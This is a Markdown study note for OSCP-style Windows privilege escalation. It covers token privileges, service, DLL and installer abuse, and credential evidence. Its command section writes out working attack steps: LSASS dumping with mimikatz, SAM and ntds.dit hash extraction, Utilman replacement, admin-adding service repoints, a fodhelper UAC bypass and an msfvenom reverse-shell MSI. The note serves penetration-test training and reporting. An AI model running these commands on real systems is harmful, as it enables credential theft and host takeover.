---
title: Windows privilege escalation techniques
description: Validate Windows service, task, DLL, installer, token, and credential paths
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - tokens
  - potato
  - uac
  - mimikatz
  - secretsdump
---

# Windows privilege escalation techniques

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/README#First pass|First-pass CLI]] · [[OSCP/05-Windows-Escalation/README#Tool manuals|Tool manuals]] · [[#Proof checklist|Proof checklist]]

## Method

1. Record `whoami /all`, groups, token privileges, hostname, domain, routes, processes, services, scheduled tasks, installed software, and accessible files.
2. Follow the process that runs with a stronger identity. Identify its executable, arguments, configuration, working directory, DLL search path, inputs, and trigger.
3. Check ACLs on each dependency. “Users can write here” matters only if the privileged process consumes that location.
4. Test one prerequisite at a time: write access, architecture, trigger, restart rights, and callback reachability.
5. Verify the resulting identity and record cleanup. A group membership or enabled privilege alone is not proof.

## Fast triage

Run these first, in-shell, before reaching for a tool:

```powershell
whoami /all                            # groups, token privileges, integrity level
whoami /priv                           # enabled Se* privileges -> see the token table
systeminfo                             # OS build + hotfixes for kernel-exploit matching
Get-LocalGroupMember Administrators     # who is local admin
```

Then route the strongest signal to its technique:

```mermaid
flowchart TD
    A["Shell as low-priv user"] --> B["whoami /all and whoami /priv"]
    B --> C{"Dangerous token privilege?"}
    C -->|"SeImpersonate / SeAssignPrimaryToken"| C1["Potato suite to SYSTEM"]
    C -->|"SeBackup / SeRestore"| C2["Copy SAM+SYSTEM or ntds.dit, dump offline"]
    C -->|"SeTakeOwnership"| C3["Own Utilman.exe, SYSTEM shell at logon"]
    B --> D{"Weak service or path?"}
    D -->|"Writable service binary or config"| D1["sc config binpath, restart"]
    D -->|"Unquoted path with a space"| D2["Plant exe in a writable segment"]
    D -->|"DLL in a writable search path"| D3["DLL hijack"]
    B --> E{"Stored creds or installer flaw?"}
    E -->|"unattend.xml / GPP / registry"| E1["Reuse creds or pass-the-hash"]
    E -->|"AlwaysInstallElevated = 1"| E2["msiexec malicious MSI to SYSTEM"]
    B --> F["Run WinPEAS / PowerUp to catch the rest"]
```

## High-value patterns

| Pattern                                 | Required chain                                                                                            |
|-----------------------------------------|-----------------------------------------------------------------------------------------------------------|
| DLL search/load hijack                  | Privileged loader, attacker-writable search location, correct DLL architecture/exports, and a trigger     |
| Scheduled task abuse                    | Useful execution account, writable action/dependency, and achievable trigger                              |
| Service path/configuration abuse        | Writable executable or argument, service restart/control, and privileged service identity                 |
| MSI repair or installer abuse           | Repair path reachable as the current user, writable artifact/configuration, and SYSTEM execution behavior |
| Credential reuse or token impersonation | Secret belongs to a relevant account and that account has the needed logon or object rights               |

## Token privileges → technique

`whoami /priv` is often the fastest win on Windows. Map an enabled `Se*` privilege straight to its abuse:

| Token privilege                          | What it grants                      | Technique                                               | Commands                                                               |
|------------------------------------------|-------------------------------------|---------------------------------------------------------|------------------------------------------------------------------------|
| `SeImpersonate` / `SeAssignPrimaryToken` | Impersonate a caller's token        | Potato suite → SYSTEM                                   | [[OSCP/Reference/Windows#SeImpersonate / SeAssignPrimaryToken|Windows]] |
| `SeBackup` / `SeRestore`                 | Read/write any file, bypassing ACLs | Copy SAM+SYSTEM or `ntds.dit`, dump offline             | [[OSCP/Reference/Windows#SeBackupPrivilege|Windows]]                   |
| `SeTakeOwnership`                        | Take ownership of any object        | Own `Utilman.exe` / `sethc.exe` → SYSTEM shell at logon | [[OSCP/Reference/Windows#SeTakeOwnershipPrivilege|Windows]]            |
| `WriteDACL` on an object                 | Rewrite an object's ACL             | Grant yourself rights, then abuse them                  | [[OSCP/Reference/Windows#writeDACL|Windows]]                           |
| `SeDebug`                                | Open any process                    | Dump LSASS or inject into a SYSTEM process              | [Priv2Admin](https://github.com/gtworek/Priv2Admin)                    |
| `SeLoadDriver`                           | Load kernel drivers                 | Load a vulnerable signed driver → kernel code exec      | [Priv2Admin](https://github.com/gtworek/Priv2Admin)                    |
| `SeManageVolume`                         | Volume maintenance                  | Arbitrary file write → DLL hijack to SYSTEM             | [Priv2Admin](https://github.com/gtworek/Priv2Admin)                    |

Use [[OSCP/Reference/Windows|Windows reference]] for command syntax and [[OSCP/06-Active-Directory/README|AD phase]] when directory permissions are part of the chain.

## CLI — technique commands

> **Placeholders:** `<ip>`/`<port>` = your callback, `<user>` = your low-priv account, `<svc>` = target service. Confirm every finding by hand before firing.

### Automated enumeration (lead generation)

```powershell
.\winPEASx64.exe                                          # broad privesc triage
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
```

### SeImpersonate / SeAssignPrimaryToken → SYSTEM (Potato suite)

```cmd
PrintSpoofer64.exe -i -c cmd               REM interactive SYSTEM shell
PrintSpoofer64.exe -c "C:\temp\rev.exe"    REM run a payload as SYSTEM
GodPotato-NET4.exe -cmd "cmd /c whoami"    REM broad .NET coverage when PrintSpoofer fails
```

Service accounts (IIS `apppool`, MSSQL) almost always hold `SeImpersonate` — this is the top web/DB-shell escalation.

### SeBackup / SeRestore → copy locked files, dump offline

```cmd
reg save HKLM\SAM    C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
robocopy /b C:\Windows\NTDS C:\temp ntds.dit   REM backup semantics bypass the file lock (on a DC)
```

```bash
secretsdump.py -sam SAM -system SYSTEM LOCAL            # local accounts
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL      # domain hashes (DC)
```

### SeTakeOwnership → own a binary → SYSTEM shell at logon

```cmd
takeown /f C:\Windows\System32\Utilman.exe
icacls C:\Windows\System32\Utilman.exe /grant <user>:F
copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
REM at the lock screen press Win+U -> SYSTEM cmd
```

### SeDebug → dump LSASS

```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```text
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

### Weak service permissions → repoint the binary

```cmd
accesschk.exe /accepteula -uwcqv "Users" *     REM services Users can modify
sc qc <svc>                                     REM inspect binpath + start type
sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"
sc stop <svc> & sc start <svc>
```

Note the required space after `binpath=`.

### Unquoted service path

```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\"
REM path C:\Program Files\My Svc\svc.exe -> plant "C:\Program Files\My.exe"
copy rev.exe "C:\Program Files\My.exe"
sc stop <svc> & sc start <svc>
```

### AlwaysInstallElevated → MSI as SYSTEM

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Both must be `0x1`, then:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o evil.msi
```

```cmd
msiexec /quiet /qn /i C:\temp\evil.msi
```

### UAC bypass (fodhelper) — medium-integrity admin → high integrity

```cmd
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "cmd.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /f
fodhelper.exe
```

### DLL hijack

```bash
msfvenom -p windows/x64/exec CMD='net localgroup administrators <user> /add' -f dll -o hijack.dll
```

Drop `hijack.dll` under the writable search-path directory the privileged loader uses, then trigger it.

## Tools

Each tag links to the commands for that tool or to the technique section that drives it. See the [[OSCP/Reference/Tools-Catalog|tool catalog]] for the cross-phase index. Automated enumeration is a lead generator; confirm every finding by hand before exploiting.

### Enumeration

| Tool                           | Use                                                                            | Tag                                                                                                                                                                              |
|--------------------------------|--------------------------------------------------------------------------------|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| WinPEAS                        | Broad automated privesc enumeration; triages most of the patterns below        | [[OSCP/Reference/Windows#Automated privesc enumeration|#automated-privesc-enumeration]] · [PEASS-ng](https://github.com/peass-ng/PEASS-ng)                                       |
| PowerUp / SharpUp              | Modifiable services, writable autoruns, unattend creds, DLL-hijack candidates  | [[OSCP/Reference/Windows#Automated privesc enumeration|#automated-privesc-enumeration]] · [PowerSploit](https://github.com/PowerShellMafia/PowerSploit)                          |
| Seatbelt                       | Host "safety" checks (tokens, creds, AV, patches) grouped by category          | [[OSCP/Reference/Active-Directory#Seatbelt|Seatbelt]] · [repo](https://github.com/GhostPack/Seatbelt)                                                                            |
| Watson / BeRoot                | Map missing KB/.NET patches to local exploits; cross-platform misconfig finder | [[OSCP/Reference/Windows#Automated privesc enumeration|#automated-privesc-enumeration]]                                                                                          |
| `whoami /all` + `whoami /priv` | Built-in: enumerate groups and token privileges first                          | [[OSCP/Reference/Windows#Windows Enumeration|#windows-enumeration]]                                                                                                              |
| accesschk                      | Find services/files the current user can modify                                | [[OSCP/Reference/Windows#Weak service permissions (accesschk)|#weak-service-permissions-accesschk]] · [Sysinternals](https://learn.microsoft.com/sysinternals/downloads/accesschk) |
| LOLBAS                         | Abuse trusted signed binaries (download/exec, bypass)                          | [[OSCP/Reference/Windows#Automated privesc enumeration|#automated-privesc-enumeration]] · [lolbas-project](https://lolbas-project.github.io/)                                    |

### Technique-specific

| Tool                                                                 | Use                                                       | Tag                                                                                                                                                                                                                  |
|----------------------------------------------------------------------|-----------------------------------------------------------|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| Potato suite (PrintSpoofer / GodPotato / JuicyPotatoNG / RogueWinRM) | Abuse `SeImpersonate` / `SeAssignPrimaryToken` for SYSTEM | [[OSCP/Reference/Windows#SeImpersonate / SeAssignPrimaryToken|#seimpersonate--seassignprimarytoken]] · [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) · [GodPotato](https://github.com/BeichenDream/GodPotato) |
| accesschk + `sc config`                                              | Repoint a modifiable service's binary, then restart       | [[OSCP/Reference/Windows#Weak service permissions (accesschk)|#weak-service-permissions-accesschk]]                                                                                                                    |
| `sc` / unquoted paths                                                | Plant an exe in a writable unquoted path segment          | [[OSCP/Reference/Windows#Unquoted Service Paths|#unquoted-service-paths]]                                                                                                                                            |
| DLL hijack                                                           | Drop a malicious DLL in a privileged loader's search path | [[OSCP/Reference/Windows#DLL Hijacking|#dll-hijacking]]                                                                                                                                                              |
| msiexec / AlwaysInstallElevated                                      | Install an MSI payload as SYSTEM                          | [[OSCP/Reference/Windows#AlwaysInstallElevated|#alwaysinstallelevated]]                                                                                                                                              |
| FODHelper / UACME                                                    | Bypass UAC to get a high-integrity token                  | [[OSCP/Reference/Windows#UAC bypass (FODHelper)|#uac-bypass-fodhelper]] · [UACME](https://github.com/hfiref0x/UACME)                                                                                                   |
| MSBuild                                                              | Run arbitrary C# past application control                 | [[OSCP/Reference/Windows#MSBuild inline tasks (application-control bypass)|#msbuild-inline-tasks-application-control-bypass]]                                                                                          |
| reg save + secretsdump (SeBackup)                                    | Copy SAM/SYSTEM/ntds.dit, dump hashes offline             | [[OSCP/Reference/Windows#SeBackupPrivilege|#sebackupprivilege]]                                                                                                                                                      |
| mimikatz / LaZagne                                                   | In-memory and stored credential extraction                | [[OSCP/Reference/Windows#Windows Credential Harvesting|#windows-credential-harvesting]] · [[OSCP/Reference/Credentials#mimikatz|mimikatz]] · [[OSCP/Reference/Credentials#LaZagne|LaZagne]]                          |
| Evil-WinRM / impacket                                                | Reuse recovered creds or hashes for a privileged shell    | [[OSCP/Reference/Active-Directory#Evil-WinRM|Evil-WinRM]] · [[OSCP/Reference/Active-Directory#Pass the Hash|pass-the-hash]]                                                                                          |

## Windows identity and privileges

Record the account, host and **current process token** together. A local administrator can run a process with a filtered token under [User Account Control](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/user-account-control/how-it-works). An elevated administrator and `NT AUTHORITY\SYSTEM` are distinct identities.

**Example.** An Administrators entry marked “Deny only” cannot grant access through an allow entry for that group in the current token. Record the group attribute and integrity level alongside the username. A privilege listed as disabled is present in the token but currently inactive.

## Services and installer policy

- **Service permissions.** The [service security descriptor](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) controls operations on the service. File and directory permissions apply to separate objects. An [icacls](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/icacls) listing for a file cannot establish who can change the service configuration.
- **Unquoted paths.** Spaces in an executable path warrant review. Preserve the exact configured path and arguments, the resolved executable and the service account. A quoted executable followed by unquoted arguments is a different case.
- **Installer policy.** Microsoft documents [AlwaysInstallElevated](https://learn.microsoft.com/en-us/windows/win32/msi/alwaysinstallelevated) as a two-scope setting. For unmanaged packages, both the machine and current user values must be `1` for this policy to grant elevation. Record which user the evidence represents. An unreadable value remains unknown.

**Worked distinction.** The [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp writeup]] describes a repair process that trusted staged scripts. That finding concerns the repair workflow. It does not establish that both installer policies were enabled.

## Scheduled tasks and persistence

**Privilege escalation** concerns the authority of a process. **Persistence** concerns access that survives a session or returns after a trigger. A scheduled task can exist without demonstrating either outcome.

For a task or autorun, record its owner, configured action, trigger and expected identity. The [task principal](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks) specifies the security context. The author field is descriptive metadata and may be out of date. Compare the [[OSCP/05-Windows-Escalation/README#Task summary|task summary]] with execution history before attributing a process to that task.

**Example.** A task attributed to an administrator may run under a standard service account. Report the configured principal and observed execution identity separately. If history is unavailable, mark execution unconfirmed.

## BloodHound and domain scope

SharpHound collects relationship data. BloodHound displays relationships such as group membership, delegated permissions and observed sessions. Record the collection time and distinguish a permission from a transient session. A session observed yesterday may already have ended.

Keep local Administrators membership tied to the named host. Document directory permissions in [[OSCP/06-Active-Directory/05-Domain-Privileges-and-Replication#Domain privilege escalation|Domain privileges]]. A graph path is a hypothesis until its individual relationships are verified.

## Credential evidence

| Evidence        | What it describes                                       | Limit on the conclusion                                           |
|-----------------|---------------------------------------------------------|-------------------------------------------------------------------|
| SAM             | Local account records on a workstation or member server | A local account name does not establish domain membership.        |
| NTDS.dit        | Directory data on a domain controller                   | A domain record does not prove a local logon occurred.            |
| LSASS           | Authentication and logon session state                  | Available material depends on the logon type and protections.     |
| NTLMv2 response | A network challenge-response exchange                   | The response is distinct from an NT hash or a plaintext password. |

**Classify the evidence before writing the finding.** An online sign-in attempt, a stored password verifier and a network response are different forms of evidence. A failed sign-in does not establish password reuse. A network response alone does not establish a successful logon.

**Reporting and prevention.** Redact sensitive values from logs, screenshots and offline audit results, including Hashcat caches. For unexpected name-resolution activity, document the client, responder and timestamp. Review unnecessary fallback protocols, proxy discovery and DNS write permissions. Requiring [SMB signing](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing) helps protect SMB sessions against relay. Its protection is specific to SMB.

[Windows credential processes](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication) · [NTLM authentication](https://learn.microsoft.com/en-us/windows/win32/secauthn/microsoft-ntlm) · [[OSCP/08-Evidence-and-Reporting/README#Screenshots and redaction|Reporting and redaction]]

## HTB examples

- [[Writeups/HTB-Machines/Logging-Writeup|Logging]]: a scheduled task loaded `settings_update.dll` from a writable staging workflow, producing a shell as `jaylee.clifton`.
- [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]]: a CheckMK MSI repair trusted staged scripts in a world-writable directory; `msiexec` executed the repair path as SYSTEM.
- [[Writeups/HTB-Machines/MonitorsFour-Writeup|MonitorsFour]]: the boundary was container-to-host rather than a classic Windows service, but the same method applied—identify the privileged consumer and its writable input.

## Proof checklist

- [ ] Current and resulting identities recorded.
- [ ] ACL/permission and privileged consumer shown.
- [ ] Trigger and timing documented.
- [ ] Payload architecture and required exports/options documented.
- [ ] Cleanup and detection notes captured.
- [ ] Restore authorized test changes to services, tasks, autoruns, files and ACLs. Compare the final state with the baseline and identify any unresolved changes.
- [ ] Remove sensitive material from report copies and retain original evidence only in the approved location.

For a local integrity check, use an existing redacted report file in the current directory. Replace the example filename with your own.

```powershell
Get-FileHash -LiteralPath '.\report-redacted.txt' -Algorithm SHA256  # Record the digest of the reviewed copy
```

Compare the digest after transfer. A matching digest confirms the same file contents. Review the redaction itself separately.
